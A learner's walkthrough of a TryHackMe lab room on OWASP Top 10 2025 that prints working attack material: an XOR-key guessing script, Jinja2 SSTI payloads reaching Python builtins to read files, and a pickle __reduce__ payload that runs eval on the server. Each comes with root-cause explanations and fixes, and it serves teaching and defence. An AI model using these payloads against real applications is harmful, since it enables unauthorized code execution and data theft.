# TryHackMe: OWASP Top 10 2025 — Insecure Data Handling
> Room URL: [https://tryhackme.com/room/owasptopten2025three](https://tryhackme.com/room/owasptopten2025three)
> Date completed: 2027‑01‑02
> Difficulty: Easy
> Category: OWASP‑Top‑10‑2025 / Web‑App‑Security‑Crypto‑Failures‑XOR‑SSTI‑Jinja2‑Insecure‑Deserialisation‑Pickle
> Status: ✅ Completed

## Room Goal
Final room of the **OWASP Top 10 (2025)** module and the last room of the **Cyber Security 101** path. Theme: applications that receive data and trust it far more than they should. Three categories, each with its own hands‑on practical on the lab VM — **A04 Cryptographic Failures** (a "note sharing" service protected by a weak shared XOR key, port **8001**), **A05 Injection** (Server Side Template Injection in a Jinja2 template, port **8000**) and **A08 Software or Data Integrity Failures** (Python `pickle` deserialisation, port **8002**). Three flags, no multiple‑choice theory, and every one is an exploitable-to-flag exercise rather than a read‑and‑click.

## Prerequisites
- The two earlier OWASP rooms are helpful but not required.
- Comfortable with: base64, `curl`, reading HTML forms, Python 3 scripting.
- Lab: **one deployed VM** with services on **8000 / 8001 / 8002**; needs AttackBox or your own box on the THM VPN.
- Tools that save time: Python 3 (stdlib `pickle`/`base64` is enough), optionally CyberChef for the XOR task.

## Setup (once, before Task 2)
1. In **Task 1**, click **Start Lab Machine** and wait for the IP — call it `MACHINE_IP`.
2. Start **AttackBox** or connect your own VM to the VPN.
3. Confirm all three ports answer before starting:
   ```bash
   for p in 8000 8001 8002; do echo -n "port $p: "; curl -s -o /dev/null -w "%{http_code}\n" http://MACHINE_IP:$p; done
   ```
   Any status (200/302/404) means the app is up; `000` means the machine isn't running or you're off the VPN.
4. Tick *"I'm ready!"* and mark Task 1 complete.

## Tasks Breakdown (step‑by‑step room workflow)

### Task 2 — A04: Cryptographic Failures (port 8001)
**Concept:** sensitive data left unprotected by missing/weak crypto — unhashed passwords, MD5/SHA‑1/DES, exposed keys, or an application "rolling its own cryptography". Prevention: bcrypt/scrypt/Argon2 for passwords, vetted libraries for encryption, secrets in a key management service rather than source or config.

**Step‑by‑step (what to do, where)**
1. Open the app in a browser: `http://MACHINE_IP:8001` — a note‑sharing service whose notes are locked. The page (and its title/hint) admits the notes are protected with a **weak shared key**, and the blobs shown are **base64 of XOR‑encrypted** text.
2. Grab the encrypted note from the page source so you can work on it outside the UI:
   ```bash
   curl -s http://MACHINE_IP:8001 | grep -iE 'note|base64|[A-Za-z0-9+/]{20,}={0,2}' | head -20
   ```
   Copy the long base64 string(s) — one per note.
3. Decrypt locally. XOR is symmetric and its keyspace here is tiny, so the attack is "try the obvious": base64‑decode, then XOR with a short candidate key. `key1` is the intended guess; cycle a few obvious variants if your instance differs:
   ```bash
   python3 - <<'EOF'
   import base64, itertools
   blobs = [
       "<paste base64 note 1>",
       "<paste base64 note 2>",
   ]
   for key in [b"key1", b"key2", b"password", b"secret", b"keys"]:
       for i, b in enumerate(blobs, 1):
           try:
               ct = base64.b64decode(b)
           except Exception:
               continue
           pt = bytes(c ^ key[j % len(key)] for j, c in enumerate(ct))
           txt = pt.decode("utf-8", errors="ignore")
           if txt.isprintable() and len(txt.strip()) > 3:
               print(f"[key={key.decode()}] note {i}: {txt.strip()[:120]}")
   EOF
   ```
   The readable line is the plaintext note; the crib of English text is what confirms you have the right key.
4. Alternatively do it in the UI: open CyberChef, build the recipe **From Base64 → XOR** with key `key1` (UTF‑8), paste a blob, read the output.
5. Work through every note — one of them contains a `THM{...}` value. Submit it and mark complete.
- **Why it works:** XOR is a reversible operation, not encryption, and the key is a 4‑character dictionary word shared across all notes. One guessed key unlocks the whole set. Fix: AES‑GCM with a server‑side key from a KMS, and never ship a "shared derivative key".

### Task 3 — A05: Injection (port 8000)
**Concept:** input handed straight to an interpreter — SQL, shell, template engine, API. Includes SQLi, command injection, **AI/prompt injection** and **SSTI**. Prevention: parameterised queries, no shell invocation, output escaping, strict input validation — treat all input as untrusted.

**Step‑by‑step (what to do, where)**
1. Open `http://MACHINE_IP:8000` — a page with an input field that **renders your text back**. That "reflects and renders" behaviour is the SSTI tell: a safe app would print the literal string.
2. Math test first, to prove the input is being evaluated as a Jinja2 expression rather than echoed:
   ```bash
   curl -s "http://MACHINE_IP:8000/?name=%7B%7B7*7%7D%7D"
   ```
   `%7B%7B7*7%7D%7D` is the URL‑encoded form of `{{7*7}}`. If the response contains **49**, the template engine executed your expression. (Literal `{{7*7}}` coming back means it's not vulnerable.)
   If the form uses a different parameter name, read it from the page: `curl -s http://MACHINE_IP:8000 | grep -i '<input'` and use that name in the query string or `--data-urlencode`.
3. Climb from "can do maths" to "can read files". Jinja2 exposes Flask globals (`request`, `lipsum`) whose `__globals__` contains Python's `__builtins__`, including `open()`:
   ```bash
   curl -s -G http://MACHINE_IP:8000/ \
     --data-urlencode "name={{ request.application.__globals__.__builtins__.open('flag.txt').read() }}"
   ```
   Equivalent shorter route if the first is filtered:
   ```bash
   curl -s -G http://MACHINE_IP:8000/ \
     --data-urlencode "name={{ lipsum.__globals__['__builtins__']['open']('flag.txt').read() }}"
   ```
4. The response body is the contents of `flag.txt` — the file sits in the same directory as the web app, so a relative path is enough. Copy the flag, submit, mark complete.
5. Optional exploration if you want to understand the chain rather than copy it: inject `{{ request.__dict__ }}` and read the exposed Flask objects.
- **Why it works:** `render_template_string(user_input)` executes `{{ }}` server‑side with full Python access, so template syntax becomes code execution. Fix: never render user input as a template; pass it as a context *variable*, and escape on output.

### Task 4 — A08: Software or Data Integrity Failures (port 8002)
**Concept:** the app trusts code, updates or data without verifying integrity or origin — unverified updates, scripts from untrusted sources, and accepting serialised blobs. Prevention: signed/checksummed artefacts, provenance, trust boundaries, and integrity checks inside CI/CD.

**Step‑by‑step (what to do, where)**
1. Open `http://MACHINE_IP:8002` — a page accepting a **base64‑encoded serialised Python object** (a pickle). It deserialises whatever you paste, with no signature or validation.
2. Build the payload locally. `pickle` calls `__reduce__` on the object it unpickles, so returning `(eval, ("<code>",))` makes the server execute that code the moment it deserialises:
   ```bash
   python3 - <<'EOF'
   import pickle, base64
   class Malicious:
       def __reduce__(self):
           return (eval, ("open('flag.txt').read()",))
   print(base64.b64encode(pickle.dumps(Malicious())).decode())
   EOF
   ```
   The output is a single base64 line beginning `gASV` — that's your payload. (Print it to a file if you'd rather curl it: append `> payload.b64`.)
3. Submit it. In the browser: paste the base64 into the app's field and submit. From the shell, POST it to the same endpoint the form uses (`curl -s http://MACHINE_IP:8002 | grep -iE '<form|input'` shows the field name and action):
   ```bash
   curl -s -X POST http://MACHINE_IP:8002/ \
     -d "data=$(cat payload.b64)"
   ```
   Adjust `data=` to the form's field name and the path to the form's action if they differ.
4. The server unpickles, `eval` runs `open('flag.txt').read()`, and the response carries the file contents — that's the flag. Submit it and mark complete.
5. Terminate the lab machine when done.
- **Why it works:** `pickle.loads()` is code execution by design — `__reduce__` lets the object choose the callable invoked during unpickling. Fix: never unpickle untrusted data; use JSON for structured input, and sign anything that must be serialised.

## Quick reference card
| Task | Where | Payload / move | Root cause |
|---|---|---|---|
| A04 Crypto | `http://MACHINE_IP:8001` | base64‑decode, XOR with `key1` | Weak shared XOR key, no real crypto |
| A05 Injection | `http://MACHINE_IP:8000` | `{{7*7}}` → 49, then `{{ request.application.__globals__.__builtins__.open('flag.txt').read() }}` | User input rendered as a Jinja2 template |
| A08 Integrity | `http://MACHINE_IP:8002` | `__reduce__` → `eval("open('flag.txt').read()")`, base64, submit | `pickle.loads()` on untrusted input |

## What I Learned
- **"Encrypted" is a claim, not a property.** XOR + base64 on a note page is obfuscation; a four‑character guessable key means the ciphertext is effectively plaintext.
- **The SSTI escalation is a chain, not a trick**: confirm evaluation (`{{7*7}}`), then walk `__globals__` → `__builtins__` → `open()`. Understanding the chain is what makes it reusable against other Jinja2 apps.
- **Deserialisation is execution.** The moment an application calls `pickle.loads()` on attacker‑supplied bytes, arbitrary code execution is already conceded — `__reduce__` is just the formal door.
- **All three are the same mistake in different clothes**: the app assumed the data was benign — benign text for the template, benign bytes for the pickle, benign confidentiality for the notes.
- **Prevention is boring and effective**: a real AEAD cipher with server‑side keys, rendering user data as *data* not template source, and JSON instead of pickle.
- **A04 appears twice in this module** (here and in the design‑flaws room) because crypto fails in several distinct ways — key exposure there, weak primitive here.

## Challenges & Observations
> - Three separate apps on three ports (`8000`, `8001`, `8002`) — check each with `curl -o /dev/null -w "%{http_code}"` before assuming a lab problem.
> - 8001: the XOR key is short and obvious by design. `key1` is the intended answer; if it doesn't fit your instance, loop `key2`/`password`/`secret` rather than building an intruder — the room's point is that the keyspace is trivial.
> - 8001 outputs can carry null bytes or mojibake when the key is wrong — a readable English sentence is the confirmation, not "no exception".
> - 8000: `{{7*7}}` must reach the server URL‑encoded if you use `curl` (`%7B%7B7*7%7D%7D` or `--data-urlencode`); pasting raw braces into a query string often gets mangled by the shell.
> - 8000: two payload variants (`request.application…` and `lipsum…`) reach the same `open()`; if one is filtered, use the other.
> - 8002: the payload must be generated with Python, not hand‑written — `pickle.dumps` handles the opcodes. Base64 anywhere in the chain (newlines from `base64` CLI output) will break submission; use Python's `base64.b64encode(...).decode()` for a single clean line.
> - 8002: if the app errors on unpickling, it's usually a truncated paste or a stray newline, not a version mismatch — re‑copy the blob.
> - This room has no conclusion task: it ends at Task 4, so the module's final checkbox is the last one.
> - Flags for all three practicals stay in‑room; only the method is recorded here.

## Useful Notes
> OWASP Top 10 2025 — Insecure Data Handling Cheat‑Sheet

**Category → mechanism → fix**
| Category | Mechanism shown | Fix |
|---|---|---|
| A04 Cryptographic Failures | base64 + XOR with a short shared key | AES‑GCM / ChaCha20‑Poly1305, KMS/Vault, rotation, Argon2 for passwords |
| A05 Injection (SSTI) | `render_template_string` on user input | Pass input as a context variable; escape output; validate input |
| A08 Integrity Failures | `pickle.loads()` on a user blob | JSON for data; sign/verify serialised artefacts; trust boundaries |

**Injection family (as listed by the room)**: SQL injection · command injection · AI/prompt injection · SSTI.

**SSTI ladder (Jinja2/Flask)**
| Step | Payload | What it proves |
|---|---|---|
| Probe | `{{7*7}}` → 49 | Input is evaluated as a template |
| Enumerate | `{{ request.__dict__ }}` | Access to Flask objects |
| Reach builtins | `request.application.__globals__.__builtins__` | Python builtins exposed |
| Execute | `...open('flag.txt').read()` | File read / RCE |

**XOR decode one‑liner**
```bash
python3 -c "import base64,sys;d=base64.b64decode(sys.argv[1]);k=b'key1';print(bytes(c^k[i%len(k)] for i,c in enumerate(d)).decode(errors='ignore'))" '<base64>'
```

**Pickle payload template**
```python
class Malicious:
    def __reduce__(self):
        return (eval, ("open('flag.txt').read()",))
```

**Safe‑alternative table**
| Dangerous | Safer |
|---|---|
| XOR / hand‑rolled cipher | AES‑GCM via a vetted library |
| `render_template_string(user_input)` | `render_template('page.html', value=user_input)` |
| `pickle.loads(untrusted)` | `json.loads(untrusted)` |
| Unsigned update/artefact | Checksum + signature verification |

> Note: the three flags are intentionally excluded from this note.

## Personal Takeaways
> This closes **Cyber Security 101**, and the last three rooms have been the same lesson from different angles: the application decides what data *is*, and every vulnerability appears where that decision was made lazily. A note is "just text" until a template executes it; a blob is "just bytes" until a deserialiser runs it; a ciphertext is "protected" until someone tries a four‑character key. The three reflexes worth keeping from this room are small and permanent: test `{{7*7}}` on any field that reflects input, never call `pickle.loads()` on anything a user can reach, and treat the word "encrypted" as a prompt to go looking for the key rather than a reason to relax.
